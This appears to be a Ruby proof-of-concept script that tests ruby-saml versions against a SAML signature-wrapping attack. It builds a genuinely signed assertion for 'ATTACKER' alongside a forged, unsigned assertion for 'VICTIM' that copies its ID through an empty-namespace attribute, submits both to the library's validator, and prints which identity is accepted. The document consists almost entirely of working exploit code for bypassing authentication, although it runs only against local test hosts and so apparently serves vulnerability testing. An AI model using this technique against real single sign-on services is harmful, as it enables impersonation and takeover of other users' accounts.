rsver=ARGV[0]
gem 'rexml','3.2.6'; gem 'nokogiri','1.16.5'; gem 'ruby-saml', "=#{rsver}"
require 'nokogiri'; require 'openssl'; require 'base64'; require 'onelogin/ruby-saml'
A="urn:oasis:names:tc:SAML:2.0:assertion"; P="urn:oasis:names:tc:SAML:2.0:protocol"
DSIG="http://www.w3.org/2000/09/xmldsig#"; C14N="http://www.w3.org/2001/10/xml-exc-c14n#"
def c14n(n); n.canonicalize(Nokogiri::XML::XML_C14N_EXCLUSIVE_1_0); end
key=OpenSSL::PKey::RSA.new(2048); cert=OpenSSL::X509::Certificate.new
cert.version=2;cert.serial=1;cert.not_before=Time.now-3600;cert.not_after=Time.now+86400
cert.subject=cert.issuer=OpenSSL::X509::Name.parse("/CN=idp.test");cert.public_key=key.public_key
cert.sign(key,OpenSSL::Digest::SHA256.new); cb=Base64.strict_encode64(cert.to_der)
now=Time.now.utc; nb=(now-300).strftime("%Y-%m-%dT%H:%M:%SZ"); na=(now+300).strftime("%Y-%m-%dT%H:%M:%SZ")
iss="http://idp.test/realm"; GID="ID_GEN"
g=%Q{<saml:Assertion xmlns:saml="#{A}" ID="#{GID}" Version="2.0" IssueInstant="#{nb}"><saml:Issuer>#{iss}</saml:Issuer>__SIG__<saml:Subject><saml:NameID>ATTACKER</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="#{na}" Recipient="http://sp.test/acs"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="#{nb}" NotOnOrAfter="#{na}"/><saml:AuthnStatement AuthnInstant="#{nb}" SessionIndex="s1"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></saml:Assertion>}
ns=g.sub('__SIG__',''); dig=Base64.strict_encode64(OpenSSL::Digest::SHA256.digest(c14n(Nokogiri::XML(ns){|c|c.strict}.root)))
si=%Q{<ds:SignedInfo xmlns:ds="#{DSIG}"><ds:CanonicalizationMethod Algorithm="#{C14N}"/><ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/><ds:Reference URI="##{GID}"><ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/><ds:Transform Algorithm="#{C14N}"/></ds:Transforms><ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/><ds:DigestValue>#{dig}</ds:DigestValue></ds:Reference></ds:SignedInfo>}
sv=Base64.strict_encode64(key.sign(OpenSSL::Digest::SHA256.new,c14n(Nokogiri::XML(si){|c|c.strict}.root)))
sig=%Q{<ds:Signature xmlns:ds="#{DSIG}">#{si}<ds:SignatureValue>#{sv}</ds:SignatureValue><ds:KeyInfo><ds:X509Data><ds:X509Certificate>#{cb}</ds:X509Certificate></ds:X509Data></ds:KeyInfo></ds:Signature>}
genuine=g.sub('__SIG__',sig)
forged=%Q{<saml:Assertion xmlns:saml="#{A}" xmlns:e="" e:ID="#{GID}" Version="2.0" IssueInstant="#{nb}"><saml:Issuer>#{iss}</saml:Issuer><saml:Subject><saml:NameID>VICTIM</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="#{na}" Recipient="http://sp.test/acs"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="#{nb}" NotOnOrAfter="#{na}"/><saml:AuthnStatement AuthnInstant="#{nb}" SessionIndex="s1"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></saml:Assertion>}
resp=%Q{<samlp:Response xmlns:samlp="#{P}" xmlns:saml="#{A}" ID="ID_RESP" Version="2.0" IssueInstant="#{nb}" Destination="http://sp.test/acs"><saml:Issuer>#{iss}</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>#{forged}#{genuine}</samlp:Response>}
s=OneLogin::RubySaml::Settings.new; s.idp_cert=cert.to_pem; s.assertion_consumer_service_url="http://sp.test/acs"
s.issuer="x"; s.idp_entity_id=iss; s.sp_entity_id="x"; s.security[:want_assertions_signed]=true
r=OneLogin::RubySaml::Response.new(Base64.strict_encode64(resp),{settings:s,skip_recipient_check:true,skip_subject_confirmation:true,allowed_clock_drift:3600})
r.is_valid?(true) rescue nil
puts "rsver=#{rsver} ATTACK collect_errors name_id=#{(r.name_id rescue 'ERR')}"
r.errors.each{|e| puts "  ERR: #{e}"}
